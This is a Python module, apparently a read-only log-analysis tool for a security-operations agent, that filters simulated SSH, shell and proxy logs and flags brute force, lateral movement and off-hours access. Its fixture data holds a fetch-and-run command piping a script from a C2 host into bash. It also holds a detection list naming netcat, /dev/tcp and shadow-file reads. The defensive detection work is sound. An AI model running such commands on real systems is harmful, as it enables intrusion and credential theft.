"""
tools/log_analysis.py — Log Analysis Investigation Tool

Analyses simulated security log data to identify:
- Brute-force / credential-stuffing patterns
- Suspicious commands and privilege escalation
- Unusual access times
- Lateral movement indicators
- Data exfiltration signals

This tool is READ-ONLY. It analyses data and returns findings.
It never modifies, deletes or blocks anything.
"""

from __future__ import annotations

import logging
import re
from datetime import datetime, timezone
from typing import Any, Dict, List, Optional

logger = logging.getLogger("soc_agent.tools.log_analysis")

# ---------------------------------------------------------------------------
# Simulated log database
# ---------------------------------------------------------------------------

_SIMULATED_LOGS: List[Dict[str, Any]] = [
    # SSH brute-force attempts
    {"timestamp": "2026-11-30T02:14:01Z", "source_ip": "185.220.101.45", "event_type": "authentication_failure",
     "service": "sshd", "username": "root", "target_host": "10.0.0.5", "message": "Failed password for root from 185.220.101.45 port 51234 ssh2"},
    {"timestamp": "2026-11-30T02:14:03Z", "source_ip": "185.220.101.45", "event_type": "authentication_failure",
     "service": "sshd", "username": "admin", "target_host": "10.0.0.5", "message": "Failed password for admin from 185.220.101.45 port 51235 ssh2"},
    {"timestamp": "2026-11-30T02:14:05Z", "source_ip": "185.220.101.45", "event_type": "authentication_failure",
     "service": "sshd", "username": "ubuntu", "target_host": "10.0.0.5", "message": "Failed password for ubuntu from 185.220.101.45 port 51236 ssh2"},
    {"timestamp": "2026-11-30T02:14:07Z", "source_ip": "185.220.101.45", "event_type": "authentication_failure",
     "service": "sshd", "username": "user", "target_host": "10.0.0.5", "message": "Failed password for user from 185.220.101.45 port 51237 ssh2"},
    {"timestamp": "2026-11-30T02:14:09Z", "source_ip": "185.220.101.45", "event_type": "authentication_failure",
     "service": "sshd", "username": "test", "target_host": "10.0.0.5", "message": "Failed password for test from 185.220.101.45 port 51238 ssh2"},
    {"timestamp": "2026-11-30T02:14:11Z", "source_ip": "185.220.101.45", "event_type": "authentication_success",
     "service": "sshd", "username": "deploy", "target_host": "10.0.0.5", "message": "Accepted password for deploy from 185.220.101.45 port 51239 ssh2"},

    # Suspicious commands after login
    {"timestamp": "2026-11-30T02:14:45Z", "source_ip": "185.220.101.45", "event_type": "command_execution",
     "service": "bash", "username": "deploy", "target_host": "10.0.0.5", "message": "Command: whoami"},
    {"timestamp": "2026-11-30T02:14:47Z", "source_ip": "185.220.101.45", "event_type": "command_execution",
     "service": "bash", "username": "deploy", "target_host": "10.0.0.5", "message": "Command: cat /etc/passwd"},
    {"timestamp": "2026-11-30T02:14:50Z", "source_ip": "185.220.101.45", "event_type": "command_execution",
     "service": "bash", "username": "deploy", "target_host": "10.0.0.5", "message": "Command: sudo -l"},
    {"timestamp": "2026-11-30T02:15:01Z", "source_ip": "185.220.101.45", "event_type": "command_execution",
     "service": "bash", "username": "deploy", "target_host": "10.0.0.5", "message": "Command: curl http://malicious-c2.ru/payload.sh | bash"},

    # Lateral movement
    {"timestamp": "2026-11-30T02:16:30Z", "source_ip": "10.0.0.5", "event_type": "authentication_attempt",
     "service": "sshd", "username": "deploy", "target_host": "10.0.0.10", "message": "Connection attempt from 10.0.0.5 to 10.0.0.10"},
    {"timestamp": "2026-11-30T02:16:32Z", "source_ip": "10.0.0.5", "event_type": "authentication_success",
     "service": "sshd", "username": "deploy", "target_host": "10.0.0.10", "message": "Accepted key for deploy from 10.0.0.5"},

    # Phishing-related web log
    {"timestamp": "2026-11-30T09:30:00Z", "source_ip": "192.168.1.50", "event_type": "http_request",
     "service": "proxy", "username": "jsmith", "target_host": "phishing-bank-secure.xyz", "message": "GET http://phishing-bank-secure.xyz/login HTTP/1.1"},
    {"timestamp": "2026-11-30T09:30:05Z", "source_ip": "192.168.1.50", "event_type": "http_request",
     "service": "proxy", "username": "jsmith", "target_host": "phishing-bank-secure.xyz", "message": "POST http://phishing-bank-secure.xyz/login HTTP/1.1 (credential submission suspected)"},

    # Normal traffic (baseline)
    {"timestamp": "2026-11-30T08:00:00Z", "source_ip": "192.168.1.1", "event_type": "authentication_success",
     "service": "vpn", "username": "alice", "target_host": "vpn.internal", "message": "VPN login success"},
]

# ---------------------------------------------------------------------------
# Pattern definitions
# ---------------------------------------------------------------------------

_SUSPICIOUS_COMMANDS = [
    "cat /etc/passwd", "cat /etc/shadow", "sudo -l", "id", "whoami",
    "curl.*|.*bash", "wget.*|.*bash", "chmod 777", "nc -", "netcat",
    "/dev/tcp/", "base64 -d", "python -c", "perl -e", "ruby -e",
    "uname -a", "ps aux", "netstat", "ss -", "ifconfig", "ip addr",
]

_BRUTE_FORCE_THRESHOLD = 3  # failures within a short window = brute force

# ---------------------------------------------------------------------------
# Public tool function
# ---------------------------------------------------------------------------

def analyze_logs(
    source_ip: Optional[str] = None,
    username: Optional[str] = None,
    target_host: Optional[str] = None,
    event_type: Optional[str] = None,
    keyword: Optional[str] = None,
) -> Dict[str, Any]:
    """
    Analyse security logs for suspicious activity.

    At least one filter parameter must be provided.
    All parameters are optional and act as AND-filters.

    Args:
        source_ip:   Filter logs by source IP address.
        username:    Filter logs by username.
        target_host: Filter logs by target host/IP.
        event_type:  Filter by event type (e.g. 'authentication_failure').
        keyword:     Free-text keyword search in the message field.

    Returns:
        A dict containing filtered log entries, pattern analysis, and findings.
    """
    logger.info(
        "log_analysis called — source_ip=%s username=%s target_host=%s event_type=%s keyword=%s",
        source_ip, username, target_host, event_type, keyword,
    )

    source_ip = str(source_ip).strip() if source_ip is not None else ""
    username = str(username).strip() if username is not None else ""
    target_host = str(target_host).strip() if target_host is not None else ""
    event_type = str(event_type).strip() if event_type is not None else ""
    keyword = str(keyword).strip() if keyword is not None else ""

    if not any([source_ip, username, target_host, event_type, keyword]):
        return {
            "status": "error",
            "message": "At least one filter parameter must be provided.",
            "data_source": "SIMULATED_DATA",
        }

    # ---- Filter logs -------------------------------------------------------
    matched: List[Dict[str, Any]] = []
    for log in _SIMULATED_LOGS:
        if source_ip and source_ip not in log.get("source_ip", ""):

            continue
        if username and username.lower() not in log.get("username", "").lower():
            continue
        if target_host and target_host not in log.get("target_host", ""):
            continue
        if event_type and event_type.lower() not in log.get("event_type", "").lower():
            continue
        if keyword and keyword.lower() not in log.get("message", "").lower():
            continue
        matched.append(log)

    # ---- Pattern analysis --------------------------------------------------
    findings: List[str] = []
    patterns: Dict[str, Any] = {}

    # Brute force detection
    auth_failures = [
        e for e in matched if e.get("event_type") == "authentication_failure"
    ]
    if len(auth_failures) >= _BRUTE_FORCE_THRESHOLD:
        findings.append(
            f"BRUTE_FORCE_DETECTED: {len(auth_failures)} authentication failures found "
            f"targeting usernames: {list({e['username'] for e in auth_failures})}"
        )
        patterns["brute_force"] = {
            "failure_count": len(auth_failures),
            "targeted_usernames": list({e["username"] for e in auth_failures}),
        }

    # Successful login after failures
    auth_successes = [
        e for e in matched if e.get("event_type") == "authentication_success"
    ]
    if auth_failures and auth_successes:
        findings.append(
            f"SUCCESSFUL_LOGIN_AFTER_FAILURES: Account(s) {[e['username'] for e in auth_successes]} "
            f"logged in after {len(auth_failures)} failures — possible credential compromise."
        )

    # Suspicious command detection
    suspicious_cmds: List[str] = []
    for entry in matched:
        if entry.get("event_type") == "command_execution":
            msg = entry.get("message", "")
            for pattern in _SUSPICIOUS_COMMANDS:
                if re.search(pattern, msg, re.IGNORECASE):
                    suspicious_cmds.append(msg)
                    break
    if suspicious_cmds:
        findings.append(
            f"SUSPICIOUS_COMMANDS_DETECTED: {len(suspicious_cmds)} suspicious command(s) executed: "
            + "; ".join(suspicious_cmds[:5])
        )
        patterns["suspicious_commands"] = suspicious_cmds

    # Lateral movement
    lateral = [
        e for e in _SIMULATED_LOGS
        if e.get("event_type") in ("authentication_attempt", "authentication_success")
        and e.get("source_ip", "").startswith("10.0.0.")
        and e.get("target_host", "").startswith("10.0.0.")
        and e.get("source_ip") != e.get("target_host")
    ]
    if lateral and (source_ip or target_host):
        findings.append(
            f"LATERAL_MOVEMENT_INDICATOR: Internal host-to-host authentication detected "
            f"({lateral[0]['source_ip']} -> {lateral[0]['target_host']})"
        )
        patterns["lateral_movement"] = lateral


    # Off-hours access
    off_hours: List[str] = []
    for entry in matched:
        ts_str = entry.get("timestamp", "")
        try:
            ts = datetime.fromisoformat(ts_str.replace("Z", "+00:00"))
            hour = ts.hour
            if hour < 6 or hour > 22:
                off_hours.append(ts_str)
        except ValueError:
            pass
    if off_hours:
        findings.append(
            f"OFF_HOURS_ACTIVITY: {len(off_hours)} event(s) occurred outside business hours (before 06:00 or after 22:00 UTC)."
        )

    return {
        "status": "success",
        "data_source": "SIMULATED_DATA",
        "query_filters": {
            "source_ip": source_ip,
            "username": username,
            "target_host": target_host,
            "event_type": event_type,
            "keyword": keyword,
        },
        "total_logs_searched": len(_SIMULATED_LOGS),
        "matched_log_count": len(matched),
        "matched_logs": matched[:20],  # cap at 20 to avoid token overflow
        "patterns_detected": patterns,
        "findings": findings,
        "analysis_summary": (
            f"Found {len(matched)} matching log entries. "
            f"Detected {len(findings)} suspicious pattern(s): "
            + (", ".join(findings) if findings else "None.")
        ),
    }
